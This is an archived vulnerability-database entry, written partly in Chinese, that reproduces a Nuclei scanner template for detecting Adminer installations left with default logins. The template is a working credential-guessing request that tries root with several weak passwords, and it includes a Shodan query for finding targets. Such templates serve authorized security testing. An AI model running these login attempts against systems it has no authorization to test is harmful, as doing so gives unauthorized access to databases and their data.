---
title: 'adminer-default-login: Adminer Default Login - Detect'
cve: ''
severity: 高危
type: ''
vendor: adminer
product: Adminer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/adminer-default-login.yaml
biupoc_url: https://poc.biu.life/ti/y0RgFfvRRyplqh_9yf4KQIhyV3zCA38DJxoYVQqIP1N5fc9WqxvZkNey73_yidZwxQfoBQCCSh4x89_NJj_iOdM
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/adminer_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/adminer-default-login.yaml
- https://s4e.io/tools/adminer-default-login-scanner
- https://www.turnkeylinux.org/forum/support/tue-20180821-0909/default-username-adminer
- https://sourceforge.net/p/adminer/discussion/960418/thread/1fd69e256d/
- https://www.adminer.org/en/password/
- https://stackoverflow.com/questions/58009920/how-to-enter-adminer-without-password
- https://www.adminer.org/
- https://www.turnkeylinux.org/forum/support/tue-20240813-1640/adminer-password-discovery-reset
- https://hub.docker.com/_/adminer/
---

# adminer-default-login: Adminer Default Login - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y0RgFfvRRyplqh_9yf4KQIhyV3zCA38DJxoYVQqIP1N5fc9WqxvZkNey73_yidZwxQfoBQCCSh4x89_NJj_iOdM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Adminer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Adminer contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: adminer-default-login

info:
  name: Adminer Default Login - Detect
  author: j4vaovo
  severity: high
  description: |
    Adminer contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.adminer.org
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 5
    shodan-query: http.title:adminer
  tags: default-login,adminer,vuln

http:
  - raw:
      - |
        POST /index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        auth[driver]=server&auth[server]=&auth[username]={{username}}&auth[password]={{password}}&auth[db]=

    attack: clusterbomb
    payloads:
      username:
        - root
      password:
        - root
        - toor
        - 123
        - 123456
        - 123456789
    host-redirects: true
    max-redirects: 1
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Create database'
          - 'Privileges'
          - 'Process list'
          - 'Adminer'
        condition: and
        case-insensitive: true

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 490a0046304402205b848aad03ca0a0d2e657a49ff3d985391a7983e22787c346f10617182d84fdd022068cec93e1cab782d87414f428dd955ac135ea3a4b023b3e35e8c96fdec294643:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_adminer-default-login-adminer-default-login-detect.yaml`](../../pocs/2025/2025_adminer-default-login-adminer-default-login-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/adminer-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/adminer_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/adminer-default-login.yaml
- https://s4e.io/tools/adminer-default-login-scanner
- https://www.turnkeylinux.org/forum/support/tue-20180821-0909/default-username-adminer
- https://sourceforge.net/p/adminer/discussion/960418/thread/1fd69e256d/
- https://www.adminer.org/en/password/
- https://stackoverflow.com/questions/58009920/how-to-enter-adminer-without-password
- https://www.adminer.org/
- https://www.turnkeylinux.org/forum/support/tue-20240813-1640/adminer-password-discovery-reset
- https://hub.docker.com/_/adminer/
